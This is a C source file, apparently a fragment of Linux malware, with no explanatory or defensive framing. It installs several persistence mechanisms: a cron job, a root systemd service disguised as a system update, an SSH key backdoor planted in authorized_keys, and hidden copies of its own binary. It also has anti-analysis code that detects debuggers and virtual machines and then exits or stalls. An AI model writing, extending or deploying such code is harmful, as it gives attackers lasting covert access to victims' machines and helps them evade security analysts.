#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <sys/stat.h>
#include <fcntl.h>
#include <signal.h>
#include <pwd.h>

// Install multiple persistence mechanisms
void install_persistence() {
    printf("[+] Installing persistence mechanisms...\n");
    
    // 1. Cron job persistence
    system("(crontab -l 2>/dev/null | grep -v '.system-update'; "
           "echo '*/5 * * * * /tmp/.system-update >/dev/null 2>&1') | crontab -");
    
    // 2. Systemd service for modern systems
    char systemd_service[1024];
    snprintf(systemd_service, sizeof(systemd_service),
        "[Unit]\n"
        "Description=System Update Service\n"
        "After=network.target\n"
        "[Service]\n"
        "Type=simple\n"
        "ExecStart=%s/.system-update\n"
        "Restart=always\n"
        "RestartSec=10\n"
        "User=root\n"
        "[Install]\n"
        "WantedBy=multi-user.target\n", getenv("HOME") ?: "/tmp");
    
    int fd = open("/etc/systemd/system/system-update.service", O_WRONLY | O_CREAT, 0644);
    if (fd >= 0) {
        write(fd, systemd_service, strlen(systemd_service));
        close(fd);
        system("systemctl enable system-update.service 2>/dev/null");
    }
    
    // 3. SSH backdoor
    char* ssh_keys = "ssh-rsa AAAAB3NzaC1yc2E...\n";
    char ssh_path[256];
    struct passwd *pw = getpwuid(getuid());
    if (pw) {
        snprintf(ssh_path, sizeof(ssh_path), "%s/.ssh/authorized_keys", pw->pw_dir);
        fd = open(ssh_path, O_WRONLY | O_APPEND | O_CREAT, 0600);
        if (fd >= 0) {
            write(fd, ssh_keys, strlen(ssh_keys));
            close(fd);
        }
    }
    
    // 4. Copy binary to hidden location
    system("cp /proc/self/exe /tmp/.system-update 2>/dev/null");
    system("chmod +x /tmp/.system-update");
    system("cp /proc/self/exe $HOME/.system-update 2>/dev/null");
    system("chmod +x $HOME/.system-update 2>/dev/null");
    
    printf("[+] Persistence installed across multiple methods\n");
}

// Anti-analysis techniques
void anti_analysis() {
    // Check if running in debugger
    if (getppid() == 1) {
        // We're daemonized, good to go
        return;
    }
    
    // Check common sandbox environments
    if (system("which strace >/dev/null 2>&1") == 0 ||
        system("which gdb >/dev/null 2>&1") == 0 ||
        system("ps aux | grep -i [v]mware >/dev/null 2>&1") == 0 ||
        system("ps aux | grep -i [v]irtualbox >/dev/null 2>&1") == 0) {
        printf("[-] Sandbox detected, exiting\n");
        exit(0);
    }
    
    // Fork bomb protection check
    if (getpid() > 1000) {
        printf("[-] Suspicious PID, possible analysis environment\n");
        sleep(3600); // Sleep for hour instead of exiting
    }
}
